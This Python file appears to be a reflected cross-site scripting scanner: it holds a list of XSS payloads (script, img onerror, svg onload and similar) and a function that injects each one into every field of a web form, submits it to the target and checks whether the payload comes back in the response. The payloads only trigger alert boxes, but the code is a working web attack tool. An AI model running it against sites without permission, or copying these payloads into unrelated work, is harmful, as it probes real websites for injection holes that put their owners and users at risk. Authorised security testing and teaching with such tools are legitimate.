import requests
from bs4 import BeautifulSoup
from urllib.parse import urljoin

# Expanded XSS payloads
XSS_PAYLOADS = [
    "<script>alert('XSS')</script>",
    "<img src=x onerror=alert('XSS')>",
    "<svg/onload=alert('XSS')>",
    "<body onload=alert('XSS')>",
    "'><script>alert(1)</script>",
    "\";alert(String.fromCharCode(88,83,83))//"
]

def test_xss(form, url):
    results = []
    action = form.get("action")
    method = form.get("method", "get").lower()
    inputs = form.find_all("input")

    # Build action URL (handle relative paths)
    target_url = urljoin(url, action) if action else url

    data = {}
    for input_tag in inputs:
        name = input_tag.get("name")
        input_type = input_tag.get("type", "text")
        if name and input_type != "submit":
            data[name] = "test"

    # Inject payloads
    for payload in XSS_PAYLOADS:
        for key in data.keys():
            test_data = data.copy()
            test_data[key] = payload

            try:
                if method == "post":
                    resp = requests.post(target_url, data=test_data, timeout=5)
                else:
                    resp = requests.get(target_url, params=test_data, timeout=5)

                # Normalize and clean response
                soup = BeautifulSoup(resp.text, "html.parser")
                response_text = soup.get_text()

                # Check for reflection of payload (basic heuristic)
                if payload in resp.text or payload.lower() in response_text.lower():
                    results.append((key, True))
                else:
                    results.append((key, False))

            except requests.exceptions.RequestException:
                results.append((key, False))

    return results
